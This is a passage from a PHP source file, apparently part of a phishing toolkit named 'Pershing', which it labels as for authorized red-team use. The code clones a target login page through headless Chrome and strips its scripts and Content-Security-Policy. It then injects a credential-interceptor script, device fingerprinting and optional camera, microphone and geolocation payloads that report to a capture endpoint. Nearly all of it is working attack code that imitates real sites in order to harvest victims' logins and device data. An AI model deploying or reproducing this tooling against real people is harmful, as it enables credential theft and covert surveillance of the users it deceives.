<?php
/**
 * cloner.php — fetch a target URL and save a self-contained copy locally.
 *
 * @deprecated Since the adaptive engine (Loom) landed, new targets should be
 *             created in `adaptive` mode. This static cloner stays wired in
 *             only for backward compatibility with existing targets that were
 *             captured before the switch. Create new targets through
 *             api/clone_v2.php (mode: adaptive) — not api/targets.php
 *             action=create (mode: clone). Scheduled for removal once all
 *             legacy targets have been re-captured or retired.
 *
 *   $result = cloner_clone(
 *       'https://example.com/login',
 *       __DIR__ . '/../targets/tg_a7f3b2',
 *       ['device-info', 'camera']        // payload modules to inject
 *   );
 *
 * Returns ['ok' => bool, 'errors' => string[], 'render_mode' => string].
 *
 * Behaviour:
 *   • Renders the target in headless Chrome (so SPAs clone correctly), then
 *     downloads its referenced assets (stylesheets, icons, images incl.
 *     srcset/lazy, <source>, <use>, poster, object/embed, and url()/@import
 *     inside CSS and inline styles).
 *   • Rewrites those references to local paths inside ./assets/.
 *   • Adds an absolute <base href="..."> so anything we didn't download still
 *     resolves to the original site instead of breaking.
 *   • Rewrites <form action> / formaction to the clone's own URL so a native
 *     submit can't silently POST to the real origin (capture is client-side).
 *   • Injects /assets/payloads/<module>.js for each requested capability,
 *     plus a small bootstrap that exposes the target slug to those scripts.
 *
 * Hard limits (defensive defaults):
 *   • 200 asset downloads per page  (CLONER_MAX_ASSETS)
 *   • 5 MB per asset                (enforced mid-download, not just after)
 *   • 12 s timeout per fetch
 *
 * Fetches are SSRF-guarded: private / reserved / loopback / link-local
 * destinations are refused, and redirects are followed hop-by-hop with the
 * same check applied to every hop.
 *
 * This is meant for authorized red-team / pentesting work only.
 */

const CLONER_USER_AGENT          = 'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 Safari/605.1.15';
const CLONER_TIMEOUT             = 12;
const CLONER_MAX_ASSET_BYTES     = 5 * 1024 * 1024;
const CLONER_MAX_ASSETS          = 200;
const CLONER_MAX_REDIRECTS       = 5;
const CLONER_RENDER_BUDGET_MS    = 20000;  // virtual-time-budget for headless render (SPAs need 15–20s)
const CLONER_RENDER_TIMEOUT_SEC  = 35;     // hard timeout on the chrome subprocess

/**
 * Public entry point.
 *
 * @param string   $url           Source URL to clone.
 * @param string   $target_dir    Absolute path where the clone will live.
 * @param string[] $payloads      Slugs of payload modules to inject.
 * @param ?string  $public_origin Pershing's public origin (e.g.
 *                                "http://localhost:2525"). Used to write
 *                                absolute URLs for downloaded assets so
 *                                the cloner's <base href> can't redirect
 *                                them back to the original site. When null,
 *                                falls back to relative paths (works only
 *                                if the page is served at "/<slug>/").
 * @return array{ok:bool, errors:string[], render_mode:string}
 */
function cloner_clone(string $url, string $target_dir, array $payloads, ?string $public_origin = null): array {
    $errors = [];
    $slug   = basename($target_dir);

    // SSRF guard on the target itself — refuse internal/reserved addresses.
    if (!cloner_url_is_safe($url)) {
        return ['ok' => false, 'errors' => ['refusing to fetch a private/reserved/loopback/link-local or unresolvable address'], 'render_mode' => 'http'];
    }

    // Try a real browser render first — this is what makes SPAs (React, Vue,
    // Inertia, vanilla fetch-based) clone correctly. Without rendering, the
    // initial HTML for those frameworks is almost empty (`<div id="root">`)
    // and the resulting clone has no visible content.
    //
    // Fall back to plain HTTP fetch when chrome isn't installed or the render
    // produced no usable output.
    [$body, $render_mode] = [null, 'http'];
    $rendered = cloner_render_with_chrome($url);
    if ($rendered['html'] !== null) {
        $body        = $rendered['html'];
        $render_mode = 'chrome';
    } else {
        if ($rendered['error'] !== null) $errors[] = 'render: ' . $rendered['error'];
        [$http_body, , $http_err] = cloner_http_get($url);
        if ($http_body === null) {
            return ['ok' => false, 'errors' => array_merge($errors, ['fetch failed: ' . $http_err]), 'render_mode' => 'http'];
        }
        $body = $http_body;
    }

    // Prepare target directories.
    @mkdir($target_dir, 0755, true);
    @mkdir($target_dir . '/assets', 0755, true);
    @mkdir($target_dir . '/captures', 0755, true);
    @mkdir($target_dir . '/audio', 0755, true);

    // Parse HTML. The xml-encoding prolog we prepend forces libxml to read
    // the bytes as UTF-8 (it otherwise assumes Latin-1 and mangles non-ASCII),
    // but it survives parsing as a stray processing-instruction node — strip
    // it back out below so saveHTML() doesn't emit an xml prolog as the first
    // line of every clone.
    if (!class_exists('DOMDocument')) {
        return ['ok' => false, 'errors' => ['php-xml extension is missing — run: apt install php-xml'], 'render_mode' => $render_mode];
    }

    $doc = new DOMDocument();
    $prev = libxml_use_internal_errors(true);
    $doc->loadHTML('<?xml encoding="UTF-8">' . $body, LIBXML_NOWARNING | LIBXML_NOERROR);
    libxml_clear_errors();
    libxml_use_internal_errors($prev);

    foreach (iterator_to_array($doc->childNodes) as $child) {
        if ($child->nodeType === XML_PI_NODE) {
            $child->parentNode?->removeChild($child);
        }
    }

    // Strip ALL <script> tags (and CSP / meta-refresh) from the source page.
    // Rationale: SPA bundles hardcode API paths like `/react/api/login` that
    // won't exist on our domain — running them would just produce network
    // errors. The DOM has already been fully rendered by Chrome, so the page
    // still looks identical without re-running the JS. Our own payloads are
    // injected AFTER this strip. NOTE: this is why JS-driven multi-step login
    // flows (e.g. Google identifier-first) cannot present their second step in
    // a static clone — that case needs proxy mode, not the cloner.
    cloner_strip_scripts($doc);

    // Absolute <base href> so anything we don't download (fonts, background
    // images referenced from inline CSS, etc.) still resolves to the origin.
    cloner_inject_base($doc, $url);

    // Keep native form submits from silently POSTing to the real origin
    // (through <base href>). Capture is handled client-side by credentials.js.
    cloner_neutralize_forms($doc, $public_origin, $slug);

    $downloaded = 0;
    $cache = [];            // abs-url => local public url  (de-dupes downloads)
    $css_origin_map = [];   // local .css filename => its original absolute url
    cloner_rewrite_all_assets($doc, $url, $target_dir, $slug, $public_origin, $downloaded, $errors, $cache, $css_origin_map);

    // Rewrite url() in inline style attributes (background-image etc.)
    cloner_rewrite_inline_style_urls($doc, $url, $target_dir, $slug, $public_origin, $downloaded, $errors, $cache);

    // Save the rewritten HTML, then inline our payloads via string injection.
    // We can't use DOMDocument for the script tags because:
    //   (a) DOMDocument escapes `<` inside text nodes, which breaks JS like
    //       `for (var i = 0; i < n; i++)`.
    //   (b) <base href> on the page redirects relative AND absolute (`/foo`)
    //       URLs to the origin site — so `<script src="/assets/payloads/...">`
    //       would 404 on the *original* host instead of loading from us.
    // Inlining sidesteps both problems and makes each clone self-contained.
    $html = $doc->saveHTML();
    if ($html === false) {
        return ['ok' => false, 'errors' => array_merge($errors, ['failed to render HTML']), 'render_mode' => $render_mode];
    }

    $html = cloner_inject_payload_html($html, $payloads, $url, '', $errors);

    if (file_put_contents($target_dir . '/index.html', $html, LOCK_EX) === false) {
        return ['ok' => false, 'errors' => array_merge($errors, ['failed to write index.html']), 'render_mode' => $render_mode];
    }

    // Post-process downloaded CSS: rewrite url()/@import for fonts/images and
    // follow nested @imports until no new CSS appears.
    cloner_postprocess_css_files($target_dir, $slug, $public_origin, $downloaded, $errors, $cache, $css_origin_map);

    if ($downloaded >= CLONER_MAX_ASSETS) {
        $errors[] = 'asset budget (' . CLONER_MAX_ASSETS . ') reached — some assets may still load from the origin site';
    }

    // Stash the render mode so the operator can see how the clone was made.
    @file_put_contents($target_dir . '/.render-mode', $render_mode, LOCK_EX);

    return ['ok' => true, 'errors' => $errors, 'render_mode' => $render_mode];
}

/* ------------------------------------------------------------------ *
 *  Headless rendering
 * ------------------------------------------------------------------ */

/**
 * Locate a Chrome / Chromium / Edge / Brave executable on the host.
 * Returns null if none is found.
 */
function cloner_find_chrome(): ?string {
    static $cached = null;
    if ($cached !== null) return $cached === '' ? null : $cached;

    $candidates = [
        '/Applications/Google Chrome.app/Contents/MacOS/Google Chrome',
        '/Applications/Chromium.app/Contents/MacOS/Chromium',
        '/Applications/Microsoft Edge.app/Contents/MacOS/Microsoft Edge',
        '/Applications/Brave Browser.app/Contents/MacOS/Brave Browser',
        '/usr/bin/google-chrome',
        '/usr/bin/google-chrome-stable',
        '/usr/bin/chromium',
        '/usr/bin/chromium-browser',
        '/snap/bin/chromium',
    ];
    foreach ($candidates as $p) {
        if (is_executable($p)) { $cached = $p; return $p; }
    }
    foreach (['google-chrome', 'chromium', 'chromium-browser', 'chrome'] as $bin) {
        $where = trim((string) @shell_exec('command -v ' . escapeshellarg($bin) . ' 2>/dev/null'));
        if ($where !== '' && is_executable($where)) { $cached = $where; return $where; }
    }
    $cached = '';
    return null;
}

/**
 * Render $url in headless Chrome and return the post-execution DOM.
 * Returns ['html' => string|null, 'error' => string|null].
 */
function cloner_render_with_chrome(string $url): array {
    $chrome = cloner_find_chrome();
    if ($chrome === null) {
        return ['html' => null, 'error' => 'no chrome/chromium found on host'];
    }

    $base_args = [
        '--disable-gpu',
        '--disable-dev-shm-usage',
        '--hide-scrollbars',
        '--no-first-run',
        '--no-default-browser-check',
        '--disable-extensions',
        '--mute-audio',
        '--user-agent=' . CLONER_USER_AGENT,
        '--dump-dom',
    ];

    // --no-sandbox is only required when running as root (Chrome refuses the
    // sandbox there). Everywhere else, keep the sandbox on — we are rendering
    // a potentially hostile page. Run Pershing as a non-root user in prod.
    if (function_exists('posix_getuid') && posix_getuid() === 0) {
        array_unshift($base_args, '--no-sandbox');
    }

    $attempts = [
        ['--headless=new', '--virtual-time-budget=' . CLONER_RENDER_BUDGET_MS],
        ['--headless'],
    ];

    foreach ($attempts as $extra) {
        $args   = array_merge([$chrome], $extra, $base_args, [$url]);
        $quoted = array_map('escapeshellarg', $args);
        $inner  = implode(' ', $quoted);

        if (cloner_has_timeout_cmd()) {
            $cmd = 'timeout ' . CLONER_RENDER_TIMEOUT_SEC . ' ' . $inner . ' 2>/dev/null';
        } else {
            $cmd = sprintf(
                'perl -e %s %d %s 2>/dev/null',
                escapeshellarg('alarm shift; exec @ARGV'),
                CLONER_RENDER_TIMEOUT_SEC,
                $inner
            );
        }

        $html = @shell_exec($cmd);
        if (is_string($html) && strlen($html) >= 100) {
            return ['html' => $html, 'error' => null];
        }
    }

    return ['html' => null, 'error' => 'render produced empty/short output'];
}

function cloner_has_timeout_cmd(): bool {
    static $has = null;
    if ($has === null) {
        $has = trim((string) @shell_exec('command -v timeout 2>/dev/null')) !== '';
    }
    return $has;
}

/**
 * Remove every <script> tag from the document. Called before payload
 * injection so the original page's JS can't run alongside our hooks.
 * Also strips <meta http-equiv="content-security-policy"> (so our inline
 * payloads aren't blocked) and <meta http-equiv="refresh"> (so the clone
 * can't bounce the visitor to the real origin).
 * Returns the number of <script> nodes removed.
 */
function cloner_strip_scripts(DOMDocument $doc): int {
    $count = 0;
    $scripts = iterator_to_array($doc->getElementsByTagName('script'));
    foreach ($scripts as $node) {
        if ($node->parentNode !== null) {
            $node->parentNode->removeChild($node);
            $count++;
        }
    }

    foreach (iterator_to_array($doc->getElementsByTagName('meta')) as $meta) {
        if ($meta->parentNode === null) continue;
        $equiv = strtolower(trim((string) $meta->getAttribute('http-equiv')));
        if ($equiv === 'content-security-policy' || $equiv === 'refresh') {
            $meta->parentNode->removeChild($meta);
        }
    }

    return $count;
}

/* ------------------------------------------------------------------ *
 *  SSRF guard
 * ------------------------------------------------------------------ */

/**
 * True unless $host resolves (or already is) a private / reserved / loopback
 * / link-local address. Unresolvable hosts are treated as unsafe. Results are
 * cached per-host for the lifetime of the request.
 *
 * NOTE: this is a pre-flight check; it does not defend against DNS-rebinding
 * (TOCTOU between this lookup and curl's own). Good enough as a guardrail for
 * operator-supplied URLs and asset hosts; proxy mode would need stronger.
 */
function cloner_host_is_safe(string $host): bool {
    static $cache = [];
    $host = trim($host, "[]");
    if ($host === '') return false;
    if (isset($cache[$host])) return $cache[$host];

    if (filter_var($host, FILTER_VALIDATE_IP)) {
        $ips = [$host];
    } else {
        $ips = [];
        $v4 = @gethostbynamel($host);
        if (is_array($v4)) $ips = array_merge($ips, $v4);
        $aaaa = @dns_get_record($host, DNS_AAAA);
        if (is_array($aaaa)) {
            foreach ($aaaa as $r) {
                if (!empty($r['ipv6'])) $ips[] = $r['ipv6'];
            }
        }
        if (!$ips) return $cache[$host] = false;
    }

    foreach ($ips as $ip) {
        if (!filter_var($ip, FILTER_VALIDATE_IP, FILTER_FLAG_NO_PRIV_RANGE | FILTER_FLAG_NO_RES_RANGE)) {
            return $cache[$host] = false;
        }
    }
    return $cache[$host] = true;
}

/** True if $url is http(s) and its host is not a private/reserved address. */
function cloner_url_is_safe(string $url): bool {
    $scheme = strtolower((string) parse_url($url, PHP_URL_SCHEME));
    if ($scheme !== 'http' && $scheme !== 'https') return false;
    $host = (string) parse_url($url, PHP_URL_HOST);
    if ($host === '') return false;
    return cloner_host_is_safe($host);
}

/* ------------------------------------------------------------------ *
 *  HTTP
 * ------------------------------------------------------------------ */

/**
 * Core fetch. Follows redirects manually so the SSRF check runs on every hop,
 * and aborts mid-download once $max_bytes is exceeded (so a huge asset can't
 * exhaust memory). $max_bytes <= 0 means "no cap" (used for the HTML page).
 *
 * @return array{0: ?string, 1: string, 2: string, 3: string}  [body, final_url, content_type, error]
 */
function cloner_curl_fetch(string $url, bool $binary, int $max_bytes): array {
    $final = $url;
    $ctype = '';
    $redirects = 0;

    while (true) {
        if (!filter_var($url, FILTER_VALIDATE_URL)) return [null, $final, $ctype, 'invalid URL'];
        if (!cloner_url_is_safe($url))              return [null, $final, $ctype, 'blocked host (private/reserved or unresolvable)'];

        $ch = curl_init($url);
        $opts = [
            CURLOPT_RETURNTRANSFER => true,
            CURLOPT_FOLLOWLOCATION => false,                       // we follow manually (SSRF re-check per hop)
            CURLOPT_CONNECTTIMEOUT => CLONER_TIMEOUT,
            CURLOPT_TIMEOUT        => CLONER_TIMEOUT,
            CURLOPT_USERAGENT      => CLONER_USER_AGENT,
            CURLOPT_SSL_VERIFYPEER => true,
            CURLOPT_SSL_VERIFYHOST => 2,
            CURLOPT_ENCODING       => '',
            CURLOPT_PROTOCOLS      => CURLPROTO_HTTP | CURLPROTO_HTTPS,
        ];
        if ($max_bytes > 0) {
            $opts[CURLOPT_MAXFILESIZE]      = $max_bytes;          // aborts when Content-Length says it's too big
            $opts[CURLOPT_BUFFERSIZE]       = 65536;
            $opts[CURLOPT_NOPROGRESS]       = false;
            $opts[CURLOPT_PROGRESSFUNCTION] = function ($res, $dltotal, $dlnow) use ($max_bytes) {
                // non-zero return aborts — covers servers that omit Content-Length
                return ($dltotal > $max_bytes || $dlnow > $max_bytes) ? 1 : 0;
            };
        }
        if (!$binary) {
            $opts[CURLOPT_HTTPHEADER] = [
                'Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
                'Accept-Language: en-US,en;q=0.9',
            ];
        }
        curl_setopt_array($ch, $opts);

        $body = curl_exec($ch);
        $http = (int) curl_getinfo($ch, CURLINFO_HTTP_CODE);
        $ctype = (string) curl_getinfo($ch, CURLINFO_CONTENT_TYPE);
        $loc  = (string) curl_getinfo($ch, CURLINFO_REDIRECT_URL);
        $err  = curl_error($ch);
        unset($ch);   // not curl_close(): deprecated since PHP 8.0/8.5 and noisy

        if ($http >= 300 && $http < 400 && $loc !== '') {
            if (++$redirects > CLONER_MAX_REDIRECTS) return [null, $final, $ctype, 'too many redirects'];
            $url   = $loc;
            $final = $loc;
            continue;
        }

        if ($body === false)                                return [null, $final, $ctype, $err ?: 'curl error'];
        if ($http >= 400)                                   return [null, $final, $ctype, "HTTP $http"];
        if ($max_bytes > 0 && strlen($body) > $max_bytes)   return [null, $final, $ctype, 'asset too large'];
        if (strlen($body) === 0)                            return [null, $final, $ctype, 'empty response'];

        return [$body, $final, $ctype, ''];
    }
}

/**
 * GET the HTML page. Follows redirects.
 *
 * @return array{0: ?string, 1: string, 2: string}  [body, final_url, error]
 */
function cloner_http_get(string $url): array {
    [$body, $final, , $err] = cloner_curl_fetch($url, false, 0);
    return [$body, $final, $err];
}

/**
 * GET an asset with a byte cap, binary-safe.
 *
 * @return array{0: ?string, 1: string}  [bytes, content_type]
 */
function cloner_http_get_binary(string $url): array {
    [$body, , $ctype, ] = cloner_curl_fetch($url, true, CLONER_MAX_ASSET_BYTES);
    return [$body, $ctype];
}

/* ------------------------------------------------------------------ *
 *  HTML transformation
 * ------------------------------------------------------------------ */

/** Insert an absolute <base href=...> as the first child of <head>. */
function cloner_inject_base(DOMDocument $doc, string $url): void {
    $head = $doc->getElementsByTagName('head')->item(0);
    if (!$head) return;

    // Drop any existing <base> (it may be relative or point elsewhere, which
    // would break asset resolution once the page is served from our host).
    foreach (iterator_to_array($doc->getElementsByTagName('base')) as $existing) {
        $existing->parentNode?->removeChild($existing);
    }

    $base = $doc->createElement('base');
    $base->setAttribute('href', $url);
    $head->insertBefore($base, $head->firstChild);
}

/**
 * Rewrite every <form action> (and formaction on submit controls) to the
 * clone's own URL. Without this, a native submit resolves the action through
 * our injected <base href> and POSTs the victim's input to the REAL origin.
 * credentials.js captures client-side regardless; this just stops the leak.
 */
function cloner_neutralize_forms(DOMDocument $doc, ?string $public_origin, string $slug): void {
    $self = $public_origin !== null ? rtrim($public_origin, '/') . '/' . $slug : '';

    foreach (iterator_to_array($doc->getElementsByTagName('form')) as $form) {
        if ($self !== '') $form->setAttribute('action', $self);
        else              $form->removeAttribute('action');   // empty => submits to current doc (the clone)
    }

    $xpath = new DOMXPath($doc);
    foreach (iterator_to_array($xpath->query('//*[@formaction]')) as $el) {
        if ($self !== '') $el->setAttribute('formaction', $self);
        else              $el->removeAttribute('formaction');
    }
}

/**
 * Download one asset (de-duped via $cache) and return its local public URL,
 * or null on failure / budget exhaustion.
 */
function cloner_localize_asset(
    string  $abs,
    string  $target_dir,
    string  $slug,
    ?string $public_origin,
    int    &$downloaded,
    array  &$errors,
    array  &$cache,
    ?array &$css_origin_map = null
): ?string {
    if (isset($cache[$abs])) return $cache[$abs];
    if ($downloaded >= CLONER_MAX_ASSETS) return null;

    [$bytes, $ctype] = cloner_http_get_binary($abs);
    if ($bytes === null) {
        $errors[] = "skipped {$abs}";
        return null;
    }

    $ext      = cloner_guess_extension($abs, $ctype);
    $filename = substr(sha1($abs), 0, 12) . ($ext !== '' ? '.' . $ext : '');
    $relpath  = "assets/{$filename}";
    $abspath  = $target_dir . '/' . $relpath;

    if (file_put_contents($abspath, $bytes, LOCK_EX) === false) {
        $errors[] = "failed to write {$relpath}";
        return null;
    }
    $downloaded++;

    $public_url = $public_origin !== null
        ? rtrim($public_origin, '/') . '/' . $slug . '/' . $relpath
        : $relpath;

    $cache[$abs] = $public_url;
    if ($css_origin_map !== null && str_ends_with($filename, '.css')) {
        $css_origin_map[$filename] = $abs;
    }
    return $public_url;
}

/** Resolve + localize a single element attribute in place. */
function cloner_rw_attr(
    DOMElement $node,
    string     $attr,
    string     $page_url,
    string     $target_dir,
    string     $slug,
    ?string    $public_origin,
    int       &$downloaded,
    array     &$errors,
    array     &$cache,
    ?array    &$css_origin_map = null
): void {
    $src = trim((string) $node->getAttribute($attr));
    if ($src === '' || str_starts_with($src, 'data:') || str_starts_with($src, '#')) return;
    $abs = cloner_resolve_url($src, $page_url);
    if ($abs === null) return;
    $local = cloner_localize_asset($abs, $target_dir, $slug, $public_origin, $downloaded, $errors, $cache, $css_origin_map);
    if ($local !== null) $node->setAttribute($attr, $local);
}

/** Rewrite a srcset-style value ("url 1x, url 2x"), keeping descriptors. */
function cloner_rw_srcset(
    string  $value,
    string  $page_url,
    string  $target_dir,
    string  $slug,
    ?string $public_origin,
    int    &$downloaded,
    array  &$errors,
    array  &$cache
): ?string {
    $out = [];
    $changed = false;
    foreach (explode(',', $value) as $part) {
        $part = trim($part);
        if ($part === '') continue;
        $seg  = preg_split('/\s+/', $part, 2);
        $u    = $seg[0];
        $desc = isset($seg[1]) ? ' ' . $seg[1] : '';
        if ($u === '' || str_starts_with($u, 'data:')) { $out[] = $part; continue; }
        $abs = cloner_resolve_url($u, $page_url);
        if ($abs === null) { $out[] = $part; continue; }
        $local = cloner_localize_asset($abs, $target_dir, $slug, $public_origin, $downloaded, $errors, $cache);
        if ($local !== null) { $out[] = $local . $desc; $changed = true; }
        else                 { $out[] = $part; }
    }
    return $changed ? implode(', ', $out) : null;
}

/**
 * Walk the document and rewrite every asset-bearing attribute to a local copy:
 * images (incl. srcset + lazy data-src), media <source>/<video>/<audio>,
 * <input type=image>, <object>/<embed>, SVG <use>, and <link> (stylesheet,
 * icon, apple-touch-icon, mask-icon, preloaded style/font/image).
 */
function cloner_rewrite_all_assets(
    DOMDocument $doc,
    string      $page_url,
    string      $target_dir,
    string      $slug,
    ?string     $public_origin,
    int        &$downloaded,
    array      &$errors,
    array      &$cache,
    array      &$css_origin_map
): void {
    // Single-URL attributes.
    $single = [
        ['img', 'src'], ['img', 'data-src'],
        ['source', 'src'],
        ['video', 'src'], ['video', 'poster'],
        ['audio', 'src'],
        ['input', 'src'],                 // type=image
        ['object', 'data'],
        ['embed', 'src'],
        ['use', 'href'], ['use', 'xlink:href'],
    ];
    foreach ($single as [$tag, $attr]) {
        foreach (iterator_to_array($doc->getElementsByTagName($tag)) as $node) {
            if (!($node instanceof DOMElement) || !$node->hasAttribute($attr)) continue;
            if ($tag === 'input' && strtolower((string) $node->getAttribute('type')) !== 'image') continue;
            cloner_rw_attr($node, $attr, $page_url, $target_dir, $slug, $public_origin, $downloaded, $errors, $cache, $css_origin_map);
        }
    }

    // srcset-style attributes.
    $srcsets = [['img', 'srcset'], ['img', 'data-srcset'], ['source', 'srcset']];
    foreach ($srcsets as [$tag, $attr]) {
        foreach (iterator_to_array($doc->getElementsByTagName($tag)) as $node) {
            if (!($node instanceof DOMElement) || !$node->hasAttribute($attr)) continue;
            $new = cloner_rw_srcset($node->getAttribute($attr), $page_url, $target_dir, $slug, $public_origin, $downloaded, $errors, $cache);
            if ($new !== null) $node->setAttribute($attr, $new);
        }
    }

    // <link> — match multi-token rel (e.g. "icon mask-icon", "preload stylesheet").
    $want = ['stylesheet', 'icon', 'shortcut', 'apple-touch-icon', 'mask-icon'];
    foreach (iterator_to_array($doc->getElementsByTagName('link')) as $node) {
        if (!($node instanceof DOMElement) || !$node->hasAttribute('href')) continue;
        $tokens = preg_split('/\s+/', strtolower(trim((string) $node->getAttribute('rel')))) ?: [];
        $is_pre = in_array('preload', $tokens, true) || in_array('prefetch', $tokens, true);
        $as     = strtolower((string) $node->getAttribute('as'));
        $match  = (bool) array_intersect($tokens, $want)
               || ($is_pre && in_array($as, ['style', 'font', 'image'], true));
        if (!$match) continue;
        cloner_rw_attr($node, 'href', $page_url, $target_dir, $slug, $public_origin, $downloaded, $errors, $cache, $css_origin_map);
    }
}

/**
 * Rewrite url(...) and @import inside a CSS string, downloading each referenced
 * resource to a local copy. Newly-downloaded CSS is added to $css_origin_map so
 * the post-process pass can follow nested @imports.
 */
function cloner_rewrite_css_urls(
    string  $css,
    string  $css_base_url,
    string  $target_dir,
    string  $slug,
    ?string $public_origin,
    int    &$downloaded,
    array  &$errors,
    array  &$cache,
    ?array &$css_origin_map = null
): string {
    // @import "x.css";  (string form, no url())
    $css = preg_replace_callback(
        '/@import\s+([\'"])(.+?)\1/i',
        function ($m) use ($css_base_url, $target_dir, $slug, $public_origin, &$downloaded, &$errors, &$cache, &$css_origin_map) {
            $raw = trim($m[2]);
            if ($raw === '' || str_starts_with($raw, 'data:')) return $m[0];
            $abs = cloner_resolve_url($raw, $css_base_url);
            if ($abs === null) return $m[0];
            $local = cloner_localize_asset($abs, $target_dir, $slug, $public_origin, $downloaded, $errors, $cache, $css_origin_map);
            return $local !== null ? '@import "' . $local . '"' : $m[0];
        },
        $css
    ) ?? $css;

    // url(...)
    $css = preg_replace_callback(
        '/url\(\s*([\'"]?)(.+?)\1\s*\)/i',
        function ($m) use ($css_base_url, $target_dir, $slug, $public_origin, &$downloaded, &$errors, &$cache, &$css_origin_map) {
            $raw = trim($m[2]);
            if ($raw === '' || str_starts_with($raw, 'data:') || str_starts_with($raw, '#')) return $m[0];
            $abs = cloner_resolve_url($raw, $css_base_url);
            if ($abs === null) return $m[0];
            $local = cloner_localize_asset($abs, $target_dir, $slug, $public_origin, $downloaded, $errors, $cache, $css_origin_map);
            if ($local === null) { $errors[] = "css-url skipped {$abs}"; return $m[0]; }
            return 'url(' . $m[1] . $local . $m[1] . ')';
        },
        $css
    ) ?? $css;

    return $css;
}

/** Walk all elements and rewrite url() inside inline style attributes. */
function cloner_rewrite_inline_style_urls(
    DOMDocument $doc,
    string      $page_url,
    string      $target_dir,
    string      $slug,
    ?string     $public_origin,
    int        &$downloaded,
    array      &$errors,
    array      &$cache
): void {
    $xpath = new DOMXPath($doc);
    $nodes = $xpath->query('//*[@style]');
    if (!$nodes) return;

    foreach ($nodes as $node) {
        $style = $node->getAttribute('style');
        if (stripos($style, 'url(') === false) continue;

        $rewritten = cloner_rewrite_css_urls(
            $style, $page_url, $target_dir, $slug, $public_origin, $downloaded, $errors, $cache
        );
        if ($rewritten !== $style) {
            $node->setAttribute('style', $rewritten);
        }
    }
}

/**
 * Post-process downloaded CSS files: rewrite url()/@import inside them so
 * fonts, images, and @import-ed stylesheets load from local copies. Loops over
 * a worklist so CSS pulled in by a nested @import is itself processed (bounded
 * to 10 passes as a backstop).
 */
function cloner_postprocess_css_files(
    string  $target_dir,
    string  $slug,
    ?string $public_origin,
    int    &$downloaded,
    array  &$errors,
    array  &$cache,
    array  &$css_origin_map
): void {
    $assets_dir = $target_dir . '/assets';
    if (!is_dir($assets_dir)) return;

    $processed = [];
    for ($iter = 0; $iter < 10; $iter++) {
        $pending = [];
        foreach (scandir($assets_dir) ?: [] as $file) {
            if (str_ends_with($file, '.css') && !isset($processed[$file])) $pending[] = $file;
        }
        if (!$pending) break;

        foreach ($pending as $file) {
            $processed[$file] = true;
            $path = $assets_dir . '/' . $file;
            $css  = @file_get_contents($path);
            if ($css === false) continue;
            if (stripos($css, 'url(') === false && stripos($css, '@import') === false) continue;

            $base_url = $css_origin_map[$file] ?? (
                $public_origin !== null
                    ? rtrim($public_origin, '/') . '/' . $slug . '/assets/' . $file
                    : 'assets/' . $file
            );

            $rewritten = cloner_rewrite_css_urls(
                $css, $base_url, $target_dir, $slug, $public_origin, $downloaded, $errors, $cache, $css_origin_map
            );
            if ($rewritten !== $css) {
                file_put_contents($path, $rewritten, LOCK_EX);
            }
        }
    }
}

/**
 * Build the payload <script> block. Order matters — it is:
 *
 *   <script> bootstrap (sets __SB_TARGET / __SB_ORIGINAL_URL / __SB_API) </script>
 *   <script> credentials.js — form-submit interceptor </script>
 *   <script> device-info / geolocation / camera / microphone </script>
 *   <script> operator-supplied custom JS (optional, last so it can override) </script>
 *
 * Each opt-in payload is read from assets/payloads/<slug>.js and inlined.
 * Missing payload files are reported via &$warnings (so a requested capability
 * that silently didn't inject is visible to the operator).
 *
 * Inlining matters: a `<script src="/assets/payloads/...">` tag would be
 * resolved through the page's `<base href>` — pointing it at the *original*
 * site and 404-ing — so cloned pages would never run our hooks.
 */
function cloner_build_payload_block(array $payloads, string $original_url, string $custom_js, ?array &$warnings = null): string {
    $payloads_dir = __DIR__ . '/../assets/payloads';

    $block = "\n<!-- pershing payloads (inlined) -->\n";

    // Bootstrap. Sets:
    //   __SB_TARGET       — slug parsed from the current URL
    //   __SB_ORIGINAL_URL — where credentials.js redirects after capture
    //   __SB_API          — absolute capture-endpoint URL builder, resilient
    //                       to a <base href> on the page.
    $block .= "<script>\n";
    $block .= '(function(){'
            . 'var p=location.pathname.replace(/\/+$/,"");'
            . 'window.__SB_TARGET=p.split("/").pop();'
            . 'window.__SB_ORIGINAL_URL=' . json_encode($original_url, JSON_UNESCAPED_SLASHES) . ';'
            . 'window.__SB_API=function(kind){'
            .   'return location.origin+"/api/capture.php?slug="'
            .   '+encodeURIComponent(window.__SB_TARGET)+"&kind="+kind;'
            . '};'
            . '})();';
    $block .= "\n</script>\n";

    // Credential interceptor — always included.
    $cred_src = @file_get_contents($payloads_dir . '/credentials.js');
    if ($cred_src !== false) {
        $block .= cloner_wrap_inline_script($cred_src);
    } elseif ($warnings !== null) {
        $warnings[] = "payload credentials.js missing";
    }

    // Device fingerprint — always included (like credentials). If it's in the
    // opt-in list it gets added by the loop below; otherwise add it here.
    if (!in_array('device-info', $payloads, true)) {
        $di_src = @file_get_contents($payloads_dir . '/device-info.js');
        if ($di_src !== false) {
            $block .= cloner_wrap_inline_script($di_src);
        } elseif ($warnings !== null) {
            $warnings[] = "payload device-info.js missing";
        }
    }

    // Opt-in modules.
    foreach ($payloads as $slug) {
        if (!preg_match('/^[a-z0-9-]+$/', $slug)) continue;
        if ($slug === 'credentials') continue;
        $path = "$payloads_dir/$slug.js";
        if (!is_file($path)) {
            if ($warnings !== null) $warnings[] = "payload '$slug' not found";
            continue;
        }
        $src = @file_get_contents($path);
        if ($src === false) {
            if ($warnings !== null) $warnings[] = "payload '$slug' unreadable";
            continue;
        }
        $block .= cloner_wrap_inline_script($src);
    }

    // Operator-supplied custom JS — last, so it can override anything above.
    $custom_js = trim($custom_js);
    if ($custom_js !== '') {
        $block .= cloner_wrap_inline_script("/* pershing custom-js */\n" . $custom_js);
    }

    $block .= "<!-- /pershing payloads -->\n";
    return $block;
}

/**
 * Splice the payload block into a freshly-cloned HTML string. Used by
 * cloner_clone() right after it saves the rewritten DOM.
 */
function cloner_inject_payload_html(string $html, array $payloads, string $original_url, string $custom_js, ?array &$warnings = null): string {
    $block = cloner_build_payload_block($payloads, $original_url, $custom_js, $warnings);
    if (preg_match('#</body\s*>#i', $html)) {
        return preg_replace('#</body\s*>#i', $block . '</body>', $html, 1);
    }
    return $html . $block;
}

/**
 * Replace the payload block in an already-saved index.html. The block lives
 * between two HTML comment markers; if they're missing (legacy clone), we
 * splice a fresh block in before </body>.
 *
 * Used by the "update" API action when the operator changes the custom JS,
